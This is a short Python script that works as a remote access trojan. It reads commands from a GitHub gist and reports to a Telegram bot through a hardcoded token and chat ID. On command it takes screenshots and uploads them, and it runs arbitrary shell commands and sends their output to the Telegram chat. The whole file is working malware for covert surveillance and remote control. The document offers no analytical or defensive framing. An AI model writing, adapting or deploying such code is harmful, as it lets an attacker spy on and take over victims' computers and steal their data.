import os, time, subprocess, tempfile, requests
from PIL import ImageGrab

TOKEN = "9139137219:AAGbYoH048TAS7kdwTBnDaOSGBJFXjGQkow"
CHAT_ID = "6967502281"
CMD_URL = "https://gist.githubusercontent.com/koko12345ykt-commits/b1078477e65f429bfd71d9ff9cd10a1d/raw/0c0da68d98c220ab26679e65f51e9167e781ca97/cmd.txt?v=2"
CLIENT_TAG = "PC-01"
POLL_SEC = 5

_last_cmd = ""

def send_text(text):
    try:
        requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                      json={"chat_id": CHAT_ID, "text": f"[{CLIENT_TAG}] {text[:4000]}"}, timeout=15)
    except Exception:
        pass

def send_file(path, name=None):
    name = name or path.split("\\")[-1]
    try:
        with open(path, "rb") as f:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", 
                          data={"chat_id": CHAT_ID}, files={"document": (name, f)}, timeout=60)
    except Exception:
        pass

def grab_screen():
    path = os.path.join(tempfile.gettempdir(), "_s.png")
    ImageGrab.grab().save(path, "PNG")
    return path

def poll_cmd():
    global _last_cmd
    try:
        txt = requests.get(CMD_URL, timeout=10).text.strip()
    except Exception:
        return ""
    if txt and txt != _last_cmd:
        _last_cmd = txt
        return txt
    return ""

def main():
    send_text("online and waiting for commands")
    while True:
        cmd = poll_cmd()
        if cmd:
            if cmd == "screen":
                p = grab_screen()
                send_file(p, "screen.png")
            elif cmd.startswith("cmd:"):
                try:
                    out = subprocess.run(cmd[4:], shell=True, capture_output=True, text=True, timeout=30)
                    res = (out.stdout or "") + (out.stderr or "")
                    send_text(f"$ {cmd[4:]}\n{res}")
                except Exception as e:
                    send_text(f"ERR: {e}")
            elif cmd == "ping":
                send_text("pong")
        time.sleep(POLL_SEC)

if __name__ == "__main__":
    main()
